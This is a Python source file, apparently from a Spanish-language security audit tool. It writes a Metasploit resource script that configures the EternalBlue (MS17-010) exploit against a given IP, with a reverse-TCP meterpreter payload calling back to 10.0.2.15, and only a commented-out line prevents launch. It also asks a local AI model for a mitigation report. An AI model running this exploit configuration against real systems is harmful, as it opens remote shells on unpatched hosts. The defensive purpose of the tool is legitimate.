


import os
import modulo_ia

def generar_script_metasploit(ip_objetivo):
    """
    Fase Ofensiva Congelada: Genera un archivo de recursos (.rc) para Metasploit
    almacenándolo dinámicamente en la carpeta raíz del proyecto.
    """
    # Detectamos de forma absoluta dónde se encuentra este script ejecutándose
    carpeta_proyecto = os.path.dirname(os.path.abspath(__file__))
    ruta_script = os.path.join(carpeta_proyecto, "ataque_preparado.rc")
    
    contenido_rc = (
        f"# =====================================================================\n"
        f"# SCRIPT DE RECURSOS AUTOMATIZADO - AGENTE INSPECTOR GADGET\n"
        f"# Objetivo asignado: {ip_objetivo}\n"
        f"# Modo de uso en Kali: msfconsole -r ataque_preparado.rc\n"
        f"# =====================================================================\n\n"
        f"use exploit/windows/smb/ms17_010_eternalblue\n"
        f"set RHOSTS {ip_objetivo}\n"
        f"set LHOST 10.0.2.15\n"
        f"set PAYLOAD windows/x64/meterpreter/reverse_tcp\n"
        f"# exploit -j  <-- EJECUCIÓN CONGELADA. Elimine el '#' si decide lanzar el test.\n"
    )
    
    with open(ruta_script, "w", encoding="utf-8") as f:
        f.write(contenido_rc)
    return ruta_script

def ejecutar_auditoria_completa(ip_objetivo, modelo_ia="qwen2.5-coder:7b"):
    """
    Fase Defensiva y Análisis: Interroga a la IA local para extraer las 
    vulnerabilidades y redactar el manual de mitigación/parcheo.
    """
    print(f"\n📡 [Módulo 5]: Solicitando telemetría de red para la IP: {ip_objetivo}...")
    
    # Simulación del reporte del servicio corriendo en el puerto para la IA
    reporte_servicio = (
        f"Análisis del objetivo {ip_objetivo}\n"
        "Puerto detectado: 445/tcp | Estado: Abierto | Servicio: Microsoft-DS (SMB)\n"
        "Fallo potencial detectado: Desbordamiento de búfer en la gestión de paquetes SMBv1 (MS17-010).\n"
    )
    
    # Prompt de doble vía para forzar la respuesta de remediación y ataque estático
    prompt_estrategico = (
        f"Actúas como un Especialista en Seguridad y Defensor de Infraestructura (Blue Team).\n"
        f"Analiza las siguientes métricas del sistema objetivo:\n{reporte_servicio}\n\n"
        f"Genera un informe estructurado con los siguientes puntos en español:\n"
        f"1. DIAGNÓSTICO DE RIESGO: Qué vulnerabilidad es y el peligro que corre el sistema.\n"
        f"2. CONFIGURACIÓN DE ARSENAL (CONTROLADO): Qué módulo de Metasploit permitiría verificar esto.\n"
        f"3. MANUAL DE PARCHEO Y MITIGACIÓN (CRUCIAL): Explica detalladamente cómo defenderse de esta falla, "
        f"qué configuraciones deshabilitar inmediatamente (por ejemplo, en el registro o servicios de Windows), "
        f"y qué parches de seguridad aplicar para bloquear este vector de forma definitiva."
    )
    
    print("🧠 [Módulo 5]: Solicitando estrategias de blindaje y análisis a Qwen...")
    informe_ia = modulo_ia.consultar_inspector(prompt_estrategico, modelo_ia)
    
    # Generamos el script .rc estático en la ubicación correcta
    ruta_rc = generar_script_metasploit(ip_objetivo)
    
    return informe_ia, ruta_rc